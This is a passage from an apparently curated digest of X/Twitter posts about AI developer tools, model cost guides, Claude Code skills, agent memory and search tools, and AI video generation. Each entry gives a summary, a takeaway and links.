  - **Essence:** The Jan 2025 post pitched swapping OpenAI for Moondream's free vision API in three lines of code. The thread gave the OpenAI-compatibility docs and a free API key, and said the catch was 5,000 queries per day. It also noted that the 2025.1.9 release improved text OCR and understanding. Update, 26 Nov 2026: console.moondream.ai no longer resolves and the free daily API is gone. moondream.ai now lists the open models and the Photon engine as free to run. The hosted Cloud costs per token (Moondream 3.1 9B A2B real-time: $0.30 per 1M input and $1.00 per 1M output tokens). The free plan includes $5 of usage credits each month.
  - **Takeaway:** Moondream is still worth a try for small vision tasks, but budget for per-token pricing and not a free daily quota.
  - **Try it:** [moondream.ai/pricing](https://moondream.ai/pricing)
  - 🏷 vision api, ocr, openai compatible, moondream
- **[Students: put 50%+ of your learning time into Nvidia Cosmos](https://x.com/normie_gautam/status/1877222339496014137)**  
  `Gautam` · `2025-01-09` · `4 replies · 143 likes · 4.5K views`
  - **Essence:** OP's advice for students pursuing AI who want to make serious money within a year: take Nvidia Cosmos, read the open repo, understand its applications, and invest more than 50% of learning time in it for a few months because the ROI will be high. Replies include a first-semester student worried he can't even write C yet and will miss the wave, a one-word agreement, and someone asking whether the advice is legit.
  - **Takeaway:** A concentrated single-stack career bet for AI students - directional rather than detailed.
  - 🏷 nvidia cosmos, robotics, ai career, students
- **[Crawl4AI: free open-source crawler built for LLMs](https://x.com/akshay_pachaar/status/1875166693154271300)** ⭐  
  `Akshay 🚀` · `2025-01-03` · `35 replies · 2.4K likes · 208.1K views`
  - **Essence:** OP argues web scraping changed for good with Crawl4AI, a free open-source crawler that outputs LLM-friendly formats (JSON, cleaned HTML, markdown), crawls multiple URLs at once, extracts media tags, links and page metadata, and supports custom hooks, user-agent spoofing, screenshots and pre-crawl JavaScript execution; he promises the GitHub repo in the next tweet, where he posts the repo link (de-wrapped from the extracted text). Replies debate whether it beats paid tools - one directly asks 'Better than @firecrawl?' - a fan says the tool is 'wicked' and even has a GPT Store assistant, a marketer calls it the new AI-scraping paradigm, and a Cohorte blog link repost drops a LlamaIndex …
  - **Takeaway:** Strong free alternative to paid scrapers; the Firecrawl comparison question is unanswered in-thread.
  - **Try it:** [github.com/unclecode/crawl4ai](https://github.com/unclecode/crawl4ai)
  - 🏷 web scraping, crawl4ai, llm tools, open source, data extraction
- **[Microsoft MarkItDown: convert any file to Markdown](https://x.com/akshay_pachaar/status/1874795304920445123)** ⭐  
  `Akshay 🚀` · `2025-01-02` · `70 replies · 3.7K likes · 403.6K views`
  - **Essence:** OP announces Microsoft's MarkItDown, a 100% open-source one-stop converter that turns PDF, Word, Excel, PPT, images and audio into Markdown with automatic EXIF/OCR/transcripts, available via CLI, Python API or Docker, with LLM-based image descriptions and batch conversion; the self-thread carries the GitHub repo link (de-wrapped from the extracted text) plus his note that he has used Docling and owes a comparison test. Replies push exactly that - 'how does it compare to docling?' - a builder replies he shipped a free REST API for MarkItDown, a Cohorte blog link reposts an LLM-landscape piece, and Jaydeep simply calls it excellent stuff from MSFT.
  - **Takeaway:** Microsoft's answer to Docling/unstructured; the Docling comparison is the open question.
  - **Try it:** [github.com/microsoft/markitdown](https://github.com/microsoft/markitdown)
  - 🏷 markitdown, document parsing, markdown, microsoft, llm tools
- **[Build a 'chat with your docs' RAG app in ~170 lines](https://x.com/akshay_pachaar/status/1811377409385709780)** ⭐  
  `Akshay 🚀` · `2024-07-11` · `31 replies · 1.3K likes · 415.9K views`
  - **Essence:** OP walks step-by-step through building a chat-with-your-docs RAG application using Cohere's Command R+ as the LLM, LlamaIndex for orchestration and Streamlit for the UI, all in about 170 lines of Python with code shared at the end. The self-thread covers the architecture diagram, loading knowledge-base documents into LlamaIndex, and the embedding model (Cohere's embed-english-v3.0) for chunks and queries. No reply digest was captured despite 31 replies.
  - **Takeaway:** Compact end-to-end RAG tutorial - a clean reference implementation of the classic doc-chat demo.
  - 🏷 rag, llamaindex, cohere, streamlit, tutorial
- **[Open-source package that makes building AI agents 10x easier](https://x.com/DhravyaShah/status/1806379496917827774)**  
  `Dhravya Shah` · `2024-06-27` · `5 replies · 308 likes · 38.3K views`
  - **Essence:** OP announces an open-source package for building AI agents - Google Calendar chat agent, GitHub agent, updating Notion/Airtable from prompts, using D1 and KV - and the self-thread details `runWithTools`: you supply prompts and functions, it asks the AI for arguments, runs them and returns a natural-language response, removing the argument and error handling developers previously wrote by hand (all on Workers, keeping their latency advantages). Because writing tools in JSON Schema is still painful, a second helper generates all the tools automatically from an OpenAPI specification. No reply digest was captured despite 5 replies.
  - **Takeaway:** Agents-SDK launch; the OpenAPI-to-tools helper is the interesting DX idea here.
  - 🏷 ai agents, function calling, openapi, cloudflare workers, developer experience
- **[Tokenizing audio: 32kHz waveform straight into codes](https://x.com/maharshii/status/1804776013857275976)**  
  `maharshi` · `2024-06-23` · `9 replies · 421 likes · 28.9K views`
  - **Essence:** OP thinks he has found a good way to tokenize audio and says he needs to look further into preprocessing; the self-thread clarifies he is using SNAC only, converting a waveform at a 32kHz sampling rate into tokens/codes - not text-first, not mel spectrograms (the browser jokes are about Opera GX). Replies point to the Tortoise TTS repo (which also uses SNAC) and the librosa library, ask whether he converts to text first, and one asks for suggestions on tokenizing 2D coordinates with temporal dependency.
  - **Takeaway:** Small build-in-public on audio tokenization with repo pointers and a follow-on research question in replies.
  - **Try it:** [http://github.com/neonbjb/tortoise-tts](http://github.com/neonbjb/tortoise-tts)
  - 🏷 audio tokenization, snac, speech models, tts, machine learning
- **[Worth-following ML and AI subreddits](https://x.com/hamptonism/status/1794885662430400654)** ⭐  
  `ₕₐₘₚₜₒₙ` · `2024-05-27` · `26 replies · 3.5K likes · 213.9K views`
  - **Essence:** OP drops a bare list of subreddits to follow: r/learnmachinelearning, r/ArtificialIntelligence, r/deeplearning, r/MachineLearning, r/machinelearningnews, r/aiArt, r/sideproject and r/MachineLearningJobs. Replies add r/LocalLLaMA, r/LLMDevs, r/mlscaling and r/singularity, and joke that someone will resell this list for $9 on Gumroad, with others agreeing OSS creators have great selling skills.
  - **Takeaway:** Quick AI community map - the reply additions complete the list.
  - 🏷 reddit, ai communities, machine learning, content discovery
- **[Ilya gave Carmack 30 papers = '90% of what matters'](https://x.com/keshavchan/status/1787861946173186062)** ⭐  
  `keshav` · `2024-05-07` · `60 replies · 4.6K likes · 877.9K views`
  - **Essence:** OP shares the tidbit that Ilya Sutskever gave John Carmack a reading list of roughly 30 research papers with the promise 'if you really learn all of these, you'll know 90% of what matters today' - hosted as a shared Arc browser folder (card: arc.net 'Ilya 30u30'), which his self-thread idly praises. Replies note you can right-click any Arc folder for a shareable link, argue you learn more implementing one paper than reading all 30, say it is a few years old and partly out of date but still a great starting point, and thank the source account.
  - **Takeaway:** Famous ML reading list with a shared-folder link - 11,171 bookmarks and counting.
  - **Try it:** [arc.net](https://arc.net)
  - 🏷 research papers, ilya sutskever, ml reading list, deep learning
- **[Pattern to learn anything with GPT-4](https://x.com/waiting4_asi/status/1643892199333953538)**  
  `Varun Mayya` · `2023-04-06` · `21 replies · 685 likes · 44.5K views`
  - **Essence:** OP's prompt sequence for learning anything: ask for a broad summary of the field, ask it to explain a concept, ask again to explain like you're five, converse with it, then finish with 'ask me 3 questions about this topic and test my answers'. His self-thread adds a screenshot of the workflow, argues all you really need for slow-changing subjects is a high-quality up-to-date syllabus, and calls GPT a teacher that is permanently fun and never exhausted. Replies confirm it works for chemistry (you can ask the dumbest doubts), note that unlike school teachers it never shuts down follow-ups, and add a missing step - re-explain in your own words and ask GPT to find the gaps, which the poster …
  - **Takeaway:** Compact, tested prompt pattern for LLM-based learning, improved in replies.
  - 🏷 prompting, learning, gpt-4, study technique
- **[Opus 5.5 cost guide: start at medium effort, not xhigh](https://x.com/Voxyz_ai/status/2103552376380457454)** ⭐  
  `Vox` · `2026-09-25` · `23 replies · 1.1K likes · 628.9K views`
  - **Essence:** Quoting ClaudeDevs' numbers (Opus 5.5 is 20% cheaper per input/output token and 60% cheaper on cache reads than Opus 5, with a calculator at /usage), OP explains the catch: at the same effort level Opus 5.5 thinks more per turn, most of all at xhigh and max, thinking is billed as output, and an output token costs 100 times a cache read - so do not carry over your Opus 5 effort level; start at medium and save xhigh and max for work where you have measured a gain. He supplies a prompt that makes Opus 5.5 read Anthropic's cost guide and audit your Claude Code setup (user and project settings, subagents in ~/.claude/agents and .claude/agents, CLAUDE.md, MCP servers). Replies reinforce the trap …
  - **Takeaway:** Directly actionable Claude Code cost-control advice plus a ready-made audit prompt to reuse.
  - 🏷 claude code, opus, token costs, prompt caching, cost optimization
- **[Job Application Agent discovers roles and applies for you](https://x.com/vaibhavhome/status/2089580618191659488)** ⭐  
  `Vaibhav Arora` · `2026-08-18` · `95 replies · 2.5K likes · 506.3K views`
  - **Essence:** OP ships a job-application agent: it discovers matching roles and applies on your behalf with full transparency, running 24 hours for you; jobappagent.com is live (upload resume plus preferences) while the local version stays open source on npm. In-thread he argues it is a mundane matching task agents should now do, that an agent is the skills, processes and infra around the model, that it uses Codex computer use under the hood (and you could rebuild it - that is why it is open source), and that browser-capable models are now very good at form completion. Replies joke that bots will now reject each other at scale, ask what it does beyond plain Codex computer use, and note that discovery is …
  - **Takeaway:** Agent product at the job-apps x browser-automation intersection; the state-recovery critique is the real engineering point.
  - **Try it:** [jobappagent.com](https://jobappagent.com) · [www.npmjs.com/package/job-application-agent](https://www.npmjs.com/package/job-application-agent)
  - 🏷 ai agents, automation, job search, browser automation, open source
- **[100 Days of Inference: gold-mine repo for inference engineers](https://x.com/karmakarthik/status/2089626750812819840)** ⭐  
  `Karthik Sathish` · `2026-08-17` · `12 replies · 1.1K likes · 158K views`
  - **Essence:** Quoting Archie Sengupta's push to 'learn about inference engineering as fast and deep as you can', OP recommends the 100-days-of-inference GitHub repo as a gold mine (his follow-up: 'It's good too'). Replies complicate the recommendation: another resource is proposed as a better starting point, one notes the repo appears abandoned at 26/100 days with the last commit four months ago, another argues the best way to learn inference is to build kernels or serving tools yourself, and people ask for prerequisites and add blogs to the list.
  - **Takeaway:** Inference-engineering learning path with the crucial caveat that the flagship repo has stalled.
  - **Try it:** [github.com/elizabetht/100-days-of-inference](https://github.com/elizabetht/100-days-of-inference)
  - 🏷 inference engineering, llm serving, learning repo, kernels
- **[Read the JAX scaling book now, thank me later](https://x.com/philhchen/status/2089536036154339504)** ⭐  
  `Phil Chen` · `2026-08-17` · `12 replies · 2.3K likes · 222.1K views`
  - **Essence:** OP shares jax-ml.github.io/scaling-book with 'read it now, thank me later', quote-tweeting Archie Sengupta's call to learn inference engineering as fast and deep as possible. Replies thank him, one says it genuinely shows how LLM training demands a heavily optimised approach, another shares their own open-source LLM inference engine thread, and one jokes the market is already saturated for this kind of advice.
  - **Takeaway:** High-value reference (4,513 bookmarks) on scaling LLM training with JAX - core reading for scale work.
  - **Try it:** [jax-ml.github.io/scaling-book](https://jax-ml.github.io/scaling-book/)
  - 🏷 llm training, scaling, jax, inference engineering, reference
- **[Google Stitch fixed my Claude Code apps' generic look](https://x.com/KienNguyen_NFT/status/2008401484577443888)** ⭐  
  `Kien Nguyen` · `2026-01-06` · `72 replies · 1.7K likes · 178.6K views`
  - **Essence:** OP's problem: everything he vibe-codes with Claude Code looks like generic AI slop, so he added Google Stitch for UI design and says the difference was instant - from 'this shit is definitely vibe coded' to something he would actually use daily (screenshots attached). His self-thread calls Stitch 'Figma for those who can't design', shows other pages, says to just talk through problems with Claude and it will suggest your stack, and admits he loves the Y2K old-web aesthetic. Replies recommend oh-my-opencode for running multiple specialised agents (Gemini for UI, Opus as orchestrator, GPT for debugging), ask what Google Stitch is, one says it still looks like shit because you cannot vibe-code …
  - **Takeaway:** Practical fix for vibe-coded UI blandness - design tool plus agent workflow, with honest skepticism in replies.
  - 🏷 vibe coding, claude code, ui design, google stitch, design tools
- **[4 lines of Python for your own open-source financial advisor](https://x.com/didier_lopes/status/1812644686378500289)** ⭐  
  `Didier Lopes` · `2024-07-15` · `93 replies · 6.1K likes · 917.7K views`
  - **Essence:** OP claims four lines of Python are enough to have your own fully open-source financial advisor: you need two API keys - OpenAI for the LLM and OpenBB for access to dozens of data vendors - with the code shared. He adds it lets users add external function-calling tools for data OpenBB lacks by default, points to the OpenBB platform path for anything with a valid Hub API key, and, because most commenters do not understand what is happening, links a post with Michael Struwig explaining how it works under the hood. No reply digest was captured despite 93 replies.
  - **Takeaway:** Neat LLM-plus-financial-data demo - a good template for agent-shaped finance tooling.
  - **Try it:** [my.openbb.co/app/platform/pat](https://my.openbb.co/app/platform/pat)
  - 🏷 openbb, finance api, llm agents, open source, financial data
- **[Builder.io's /visual-edit skill turns local code into a Figma-like canvas](https://x.com/Steve8708/status/2105376370838974842)** 🎬 ⭐  
  `Steve (Builder.io)` · `2026-09-30` · `27 replies · 62 reposts · 799 likes · 45.8K views · 1,082 …`
  - **Essence:** Steve (Builder.io) announces /visual-edit, an open-source skill that opens a running local app as URL-backed iframe screens on a Figma-style canvas so agents and humans can make visual edits. The self-thread then hands over the source (github.com/BuilderIO/skills), points to Agent-Native Design, gives the install command (npx @agent-native/core@latest skills add visual-edit) and answers how edits travel: the agent gets a prompt back containing a diff plus metadata such as each element's origin line of code. The captured replies are few but substantive and map straight onto that thread - Logan asks whether an edit 'lands as a diff or as a prompt back to the agent' (the thread answers: a …
  - **Takeaway:** Reusable agent skills are becoming the distribution unit for dev tooling - a free OSS skill is how Builder.io puts its Design surface inside every coding agent.
  - **Try it:** [github.com/BuilderIO/skills/tree/main/skills/visual …](https://github.com/BuilderIO/skills/tree/main/skills/visual-edit)
  - 🏷 claude-skills, visual-editing, ui-design, agents, open-source
- **[Claude Code skill reverse-engineers any video into a remake recipe](https://x.com/pratyushrungta/status/2105690139330773265)** 🎬  
  `Pratzyy` · `2026-10-01` · `26 replies · 13 reposts · 231 likes · 19.4K views · 322 …`
  - **Essence:** Pratzyy's Claude Code skill /dissect takes any video apart and writes a recipe for remaking its format, demoed left-vs-right on a Kurzgesagt short. The self-thread expands the pitch: it breaks down picture (every cut, shot, caption style, transition), words (transcript, hook, story beats), voice (pace, pauses, pitch), sound (music, SFX, loudness) and audience (most-replayed moments, top comments), accepts YouTube/X/Instagram/TikTok links, and emits one blueprint .md anyone or any AI can follow; install is '/plugin marketplace add 0xpratzyy/dissect' and it is free/open source. The one substantive captured reply sets the quality bar - Thomas M.: 'I like the idea, but you have to say that …
  - **Takeaway:** Reverse-engineering media into a reusable 'recipe' as an agent skill - a template for format-cloning and content-repurposing workflows.
  - 🏷 claude-skills, video-analysis, content-repurposing, agent-workflow
- **[ChatGPT can now build and deploy MCP servers on ChatGPT Sites](https://x.com/thsottiaux/status/2105519215092584786)** ⭐  
  `Tibo` · `2026-09-30` · `414 replies · 373 reposts · 4,990 likes · 768.8K views · …`
  - **Essence:** Tibo (OpenAI) quote-tweets Max Stoiber's launch to say you can now build and deploy MCP servers right through ChatGPT, then restrict their access to anyone you want or share them with the world; the quoted demo runs on '@sites create a todo list', which creates the MCP server, deploys it to Sites and turns it into a plugin. The quoted thread also carries Dishwasher's developer question about whether OpenAI-hosted infrastructure will eventually run backends for plugin extensions, since running a backend is the hard part. Captured replies turn skeptical: TEAGÁ 'nobody cares about Sites and Maps', Tucker King 'Hope people actually use the restrict button', and dearlordylord reporting a live …
  - **Takeaway:** MCP servers become one-click hosted products inside ChatGPT - distribution for MCP builders just got much bigger; watch the hosting, permissions and backend story.
  - 🏷 mcp, chatgpt, plugin-hosting, openai, developers
- **[OpenClaw cut 400k LOC of tests with a test-audit skill, coverage intact](https://x.com/steipete/status/2103147927313199260)** ⭐  
  `Peter Steinberger 🦞` · `2026-09-24` · `230 replies · 363 reposts · 6,699 likes · 1.3M views · …`
  - **Essence:** Peter Steinberger reports that OpenClaw deleted around 400k LOC of its own tests with almost no change in code coverage, crediting a test-audit skill (linked card: openclaw/.agents/skills/test-audit/SKILL.md). His diagnosis: modern models love writing tests for every tiny change even when those tests aren't useful. The self-thread adds the actual technique - 'If you just tell the agent to clean up, it will stop far too early. Give it an ambitious goal', e.g. 'remove 20% of the least useful tests while maintaining code coverage within 2%' - and five days later he notes 'That /goal is still running.' David Cramer's reply extends the argument: models 'also love rewriting tests when they change …
  - **Takeaway:** Sharpest AI-quality insight in the set: agent-written tests inflate coverage without value, and an audit skill is a cheap way to claw the bloat back.
  - **Try it:** [github.com/openclaw/openclaw](https://github.com/openclaw/openclaw)
  - 🏷 ai-testing, code-quality, claude-skills, tech-debt, agents
- **[One prompt, 8 hours: Claude Code generated an entire app launch video](https://x.com/LexnLin/status/2104148233106723099)** 🎬  
  `Leon Lin` · `2026-09-27` · `86 replies · 47 reposts · 1,279 likes · 90.1K views · 1,315 …`
  - **Essence:** Leon Lin gave Claude Code (Opus 5.5) one prompt to make a launch video for a fake calendar app and claims everything you see and hear - name, logo, UI, animations, soundtrack, sound effects - is code, after it 'cooked for about 8h'. The self-thread drops the repo (github.com/Leonxlnx/claude-launchvideo) with code, soundtrack and video in it, clarifies the 8h includes reviews and recording (the cloud agent took 30 min), and the author concedes the criticism himself: 'the soundeffects and bg soundtrack don't really match this type of video'. Replies agree on visuals but not audio: mehdi calls it 'by far the best launch video generated by opus 5.5 by a mile', Witti says it is 'master-class' …
  - **Takeaway:** End-to-end launch-video production from one prompt is now a working demo - worth planning agent-generated video into your own launch pipeline.
  - 🏷 claude-code, opus-5.5, video-generation, launch-marketing, opensource
- **[MoneyPrinterTurbo: free AI tool that turns a topic into short videos](https://x.com/innopro_/status/2103079514641248590)** 🎬  
  `Innopro` · `2026-08-20` · `10 replies · 71 reposts · 481 likes · 65.4K views · 813 …`
  - **Essence:** Innopro hypes MoneyPrinterTurbo, a free tool from a Chinese developer that (claimed) passed 100,000 GitHub stars and turns a topic into finished TikToks, Reels and Shorts: give it a topic, AI writes the script, generates voice and subtitles, finds visuals and assembles the video. It quote-tweets Mike's roundup of all free AI resources in 2026, which is what frames this as a free-AI win. There is no self-thread, so the four captured replies carry the reaction and they are thin: notgwapo worries about misuse - 'wonder how long till everyone's using it to spam stuff' - Tom asks 'What is the name of this tool?' (no captured reply answers it), and one reply is an unrelated hotel ad. Sentiment is …
  - **Takeaway:** MoneyPrinterTurbo is the current default for automated short-form video - useful as the baseline competitor if you build anywhere near AI video.
  - **Try it:** [github.com/harry0703/MoneyPrinterTurbo](https://github.com/harry0703/MoneyPrinterTurbo)
  - 🏷 ai-video, short-form, open-source, automation, content-creation
- **[Claude recreated a SpaceX explainer video in another video's style](https://x.com/InfiniteJulian0/status/2103170841773314183)** 🎬  
  `Julian Alvarez` · `2026-09-22` · `9 replies · 22 reposts · 437 likes · 45.4K views · 381 …`
  - **Essence:** Julian Alvarez downloaded DreW's animated video (quoted credit: 'Made with @claudeai Opus 5.5'), handed it to Claude with 'create an animated video in the style of the attached video. make a video that visualizes how a SpaceX rocket works', left it overnight and woke up to the result. The self-thread shows he already sees the business angle - 'unreal, huge content opportunities unlocked here' and 'so curious to try this as an editing style for reels' - and answers a cost question with the runtime: 'not sure but it took 1hr and 12 min'. Replies are uniformly amazed with a practical undertow: 'wtf this is great', 'the jump from prompt to something you'd actually watch is wild', 'instant …
  - **Takeaway:** Style-transfer video generation from a single reference clip is a repeatable pattern for explainer content - one overnight agent run, no editor.
  - 🏷 claude, opus-5.5, video-generation, style-transfer, explainer
- **[Theo's guide to getting the most out of Opus 5.5](https://x.com/theo/status/2103276852618068458)** 🎬  
  `Theo - t3.gg` · `2026-09-25` · `46 replies · 41 reposts · 1,478 likes · 130.2K views · …`
  - **Essence:** Theo (t3.gg) drops his guide to maximizing success with Opus 5.5, crediting Addy Osmani's writeup. The self-thread supplies what the main tweet lacks: a link tweet to the writeup (card: 'Getting the most out of Opus 5.5 in Claude and Claude Code' on the claude.dev blog) and his blunt rule of thumb - 'If you're struggling to identify when to use each model, just use Opus 5.5. The cases where the others make sense are incredibly rare.' Replies are mostly celebratory and slightly needy: Addy Osmani 'Great video and more to come!', Bilal Bakr 'Just what I was waiting for! Now we need a vs Fable & Astra vid', and Ansh Nanda asking 'What's the link to the write up?' - a gap the thread's link …
  - **Takeaway:** A distilled Opus 5.5 usage guide from Theo is worth an hour before your next build - treat it as the practical companion to the model's release notes.
  - 🏷 opus-5.5, prompting, guide, claude, workflow
- **[$3.6 and 16 minutes: Opus 5.5 rendered a philosophy animation](https://x.com/HarveenChadha/status/2102759892507398309)** 🎬  
  `Harveen Singh Chadha` · `2026-09-23` · `13 replies · 26 reposts · 517 likes · 50.9K views · 691 …`
  - **Essence:** Harveen Singh Chadha reveals the 'embarrassingly simple' prompt behind his Opus 5.5 clip - 'Create a pure javascript animation. 30s-60s whimsical hand drawn collage style with appropriate audio on the topic what is the purpose of life?' - and states the economics: one shot, Opus wrote the script and everything, 16 minutes, 19k tokens, $3.6, quoting his earlier post of the finished animation. There is no self-thread, but the replies are the most pointed in this set: Kamaljot Singh challenges the numbers directly ('19K tokens and $3.6 cost? Math ain't mathing'), AT asks 'What was the effort level?', Levi asks 'What JS library does it use?', chriscardoza asks 'are you able to share the git …
  - **Takeaway:** A concrete cost benchmark for AI-generated animation - ~19K tokens and $3.6 for a 30-60s piece is handy for content budgeting.
  - 🏷 opus-5.5, prompting, animation, javascript, cost-benchmark
- **[Aikido open-sources Altar-1, an open-weight security model for on-prem use](https://x.com/AikidoSecurity/status/2102035136678400056)** 🎬  
  `Aikido` · `2026-09-21` · `86 replies · 257 reposts · 1,540 likes · 515.3K views · …`
  - **Essence:** Aikido announces Altar-1, its first open-weight security model, pitched as 'frontier-grade defensive AI, built to deploy. Own your own security'. The self-thread does the heavy lifting: it links the full announcement ('Aikido Altar: open-weight AI for sovereign security'), a deployable Hugging Face repo (AikidoSec/altar-1), and a naming aside about Ghent's 1432 Adoration of the Mystic Lamb altarpiece. The captured reply tab is thin - one genuine 'nice' from SIGKITTEN plus an unrelated job-board ad among the 86 replies - so this is a reach post whose engagement (515.3K views, 257 reposts, 1,540 likes, 1,168 bookmarks) comes from the launch itself rather than from debate. Worth following for …
  - **Takeaway:** Open-weight, deploy-on-prem security AI shows enterprises increasingly want models inside their own perimeter - relevant if you ship security or compliance features.
  - **Try it:** [www.aikido.dev/blog/aikido-altar-open-weight-ai-sove …](https://www.aikido.dev/blog/aikido-altar-open-weight-ai-sovereign-security)
  - 🏷 open-weight-models, cybersecurity, on-prem-ai, pentesting, model-release
- **[Medium: the full Claude Code setup for bug bounty hunting, prompts included](https://x.com/lostsec_/status/2092953207895114233)** 🎬  
  `Coffin` · `2026-08-27` · `19 replies · 105 reposts · 678 likes · 29.1K views · 658 …`
  - **Essence:** Coffin (lostsec) shares his longest Medium article yet, consolidating the methods, setups and workflows from his three recent Claude videos with every prompt included so readers can copy, paste and try them, specifically for bug bounty hunting. The self-thread answers a setup question in four words: 'claude with openrouter'. The captured replies show what practitioners actually want to know: APC_MOD asks whether 'abliterated open weights + OpenCode would be a good setup for BB' - i.e. uncensored local models plus an open agent - and xofin reports a practical blocker, Burp Suite activation failing under WSL 2. Sentiment is engaged and tool-shopping rather than skeptical. 19 replies, 678 …
  - **Takeaway:** A consolidated, prompt-included Claude Code workflow - reasonable reference material if you are formalizing an agent setup for security work.
  - **Try it:** [lostsec.medium.com/the-best-claude-code-setup-for-bu …](https://lostsec.medium.com/the-best-claude-code-setup-for-bug-bounty-hunting-a16a0a50e811?sk=0886439546737f5e5193c9985273d578)
  - 🏷 claude-code, bug-bounty, cybersecurity, prompting, workflow
- **['Judge me' idea: GPT-4 analyses your tweets to judge your character](https://x.com/sesurendhar/status/1641527469911212037)**  
  `Surendhar` · `2023-03-30` · `3 likes · 502 views · 1 bookmarks`
  - **Essence:** No replies and no thread of its own: this tweet is an idea pitched into @krishnerkar's challenge - 'i'm bored, drop some random crazy ideas/experiments to build with GPT-4. i'll pick the one with most likes and ship it in 24 hours'. The proposal is concrete enough to ship in a day: the user enters a Twitter user id, the app fetches that account's posted tweets and liked tweets (images included, since GPT-4 had just gained image support), then judges the person's character from them - 'Name it judge me!'. It drew no visible traction in this capture: 0 replies, 3 likes, 1 bookmark, 502 views, which is what you'd expect from a one-off reply in a busy build-in-24h thread.
  - **Takeaway:** Mundane early GPT-4 gimmick idea; little value beyond an example of personality-analysis demos.
  - 🏷 gpt-4, app-idea, twitter-api, personality-analysis
- **[ego (lite) lets GPT learn skills by watching YouTube tutorials](https://x.com/ego_agent/status/2099513701770633350)** 🎬  
  `ego` · `2026-09-14` · `5 replies · 2 reposts · 33 likes · 4,402 views · 27 …`
  - **Essence:** ego announces that GPT can now learn skills by watching YouTube tutorials with ego (lite): GPT-5.6 Sol watched a tutorial at 1.5x, switched Spaces and recreated the quiz workflow in Google Forms from memory in 36m50s using 64 ego-browser calls, claimed 'totally executable'. There is no self-thread, so the three captured replies carry the reception and they are uniformly positive: a Chinese-language viewer '我擦 还能这样玩 可以多来点这样的showcase哈哈' (whoa, didn't know you could do this - want more showcases), RAZA 'This is a fascinating step toward AI learning workflows by observation', and Alice 'learning a skill from a YouTube tutorial and recreating it end to end is seriously impressive'. No skepticism …
  - **Takeaway:** Agents acquiring skills from YouTube is a real distribution channel for tutorials - worth testing if your product needs browser automation learned from video.
  - 🏷 browser-agents, youtube, skill-learning, gpt-5.6, automation
- **[Leviathan: open-source indexer lets agents search 1M records in ~436 tokens](https://x.com/joshuagunnn/status/2107108554192941493)** ⭐  
  `joshua` · `2026-10-05` · `72 replies · 179 reposts · 2.5K likes · 116.7K views · 3.8K …`
  - **Essence:** joshua (@joshuagunnn) open-sources Leviathan (github.com/elstongun/leviathan): one Rust binary so agents search any-size databases without reading them — point at JSONL, CSV or SQLite, or pipe Postgres, MySQL, DuckDB or Mongo; it infers the schema, builds a full-text index and returns short cited cards at ~450 tokens whether 10K or 1M rows. Self-thread: agents reason over five records but drown in a million (grep, paging APIs, dumping whole history into context); at 1M rows 99% of questions get a relevant record in the top 5 with 33ms median, worst case 602 tokens versus grep's 9.7M; under ~100K rows grep is honestly fine. CLI first, MCP optional, because MCP schemas tax every session while …
  - **Takeaway:** Save for agent-plus-large-data work; the token math (436 vs 107K) and CLI-first-over-MCP rule are the keepers — verify BM25/FTS limits before adopting.
  - **Try it:** [github.com/elstongun/leviathan](https://github.com/elstongun/leviathan)
  - 🏷 ai-agents, rag, search, rust, mcp, databases
- **[Devin Dreaming plus Agent Memory Repo: Git-versioned memory graph as OSS standard](https://x.com/cognition/status/2107165034463867001)** 🎬 ⭐  
  `Cognition` · `2026-10-05` · `126 replies · 331 reposts · 2.4K likes · 512.1K views · …`
  - **Essence:** Cognition (@cognition) introduces Dreaming: across sessions Devin builds a memory graph of how you work, and at night it self-improves that memory to remove stale records and discover latent information; alongside it they are creating an OSS standard, Agent Memory Repo (cognition.com/agent-memory-repo; explainer at devin.ai/blog/memory-and-dreaming). Self-thread: memory records live in files versioned with Git — a simple primitive that unlocks a message board across agent sessions — and in early tests a swarm of Devins used the memory to coordinate at large scale without being prompted. Replies: Jared Zoneraich and Chris Wozniczek say they can retire their git-brain and studio-brain repos …
  - **Takeaway:** Watch the OSS Agent Memory Repo spec — Git-versioned memory files as a cross-session message board is the pattern to copy even outside Devin.
  - **Try it:** [cognition.com/agent-memory-repo](https://cognition.com/agent-memory-repo) · [devin.ai/blog/memory-and-dreaming](https://devin.ai/blog/memory-and-dreaming)
  - 🏷 ai-agents, agent-memory, devin, oss-standard, git
- **[ASD-STE100 skill kills terminal slop: agents write in Simplified Technical English](https://x.com/0xpili_/status/2106377863163507162)** ⭐  
  `pili 🪴` · `2026-10-02` · `59 replies · 150 reposts · 3.4K likes · 320.1K views · 6.1K …`
  - **Essence:** pili (@0xpili_) quotes Karpathy's Oct 2 thread on understanding LLM outputs (tip: ask the LLM to explain in ASD-STE100) and ships the skill: agents write in ASD-STE100, Simplified Technical English, and terminal slop drops drastically (github.com/0xpili/simplified-technical-english). Self-thread: the skill is much better short-term, unsure long-term; invites try-and-report feedback. Replies: Steven Elliott calls it life-changing; Piyush tried it and asks whether the skill beats just asking the agent for ASD-STE output; Alpha Desk asks why not a one-liner in agents.md; Farzin wants a copywriting skill (GPT is bad at copy); interplato asks about token limits; danigonlinea considered …
  - **Takeaway:** Try the skill for agent-written prose; the open question — skill vs one-liner vs output style — is worth testing yourself.
  - **Try it:** [github.com/0xpili/simplified-technical-english](https://github.com/0xpili/simplified-technical-english)
  - 🏷 asd-ste100, agent-skills, technical-writing, llm-slop
- **[REA: open-source toolkit gives your AI agent reverse-engineering via MCP and CLI](https://x.com/_vmlops/status/2106690704244420687)** ⭐  
  `Vaishnavi` · `2026-10-04` · `80 replies · 657 reposts · 6.3K likes · 300K views · 9.1K …`
  - **Essence:** Vaishnavi (@_vmlops) launches REA (Reverse Engineer Anything): an open-source toolkit bringing reverse-engineering to AI agents via MCP and CLI — decompile apps and native binaries, trace execution and inspect evidence, recreate features for your own stack (github.com/morluto/rea). Replies are thin (thanks plus ads), so the value is the launch itself. 80 replies, 657 reposts, 6.2K likes, 9.1K bookmarks, 300K views.
  - **Takeaway:** Save for agent-driven RE work; verify MCP tool quality before wiring it into your agent.
  - **Try it:** [github.com/morluto/rea](https://github.com/morluto/rea)
  - 🏷 reverse-engineering, mcp, ai-agents, open-source
- **[Deleted 800K lines of unit tests from the monorepo: 3 hypotheses on why tests hurt agents](https://x.com/shcallaway/status/2106142042405453879)** ⭐  
  `Sherwood` · `2026-10-02` · `377 replies · 248 reposts · 3.3K likes · 621.1K views · …`
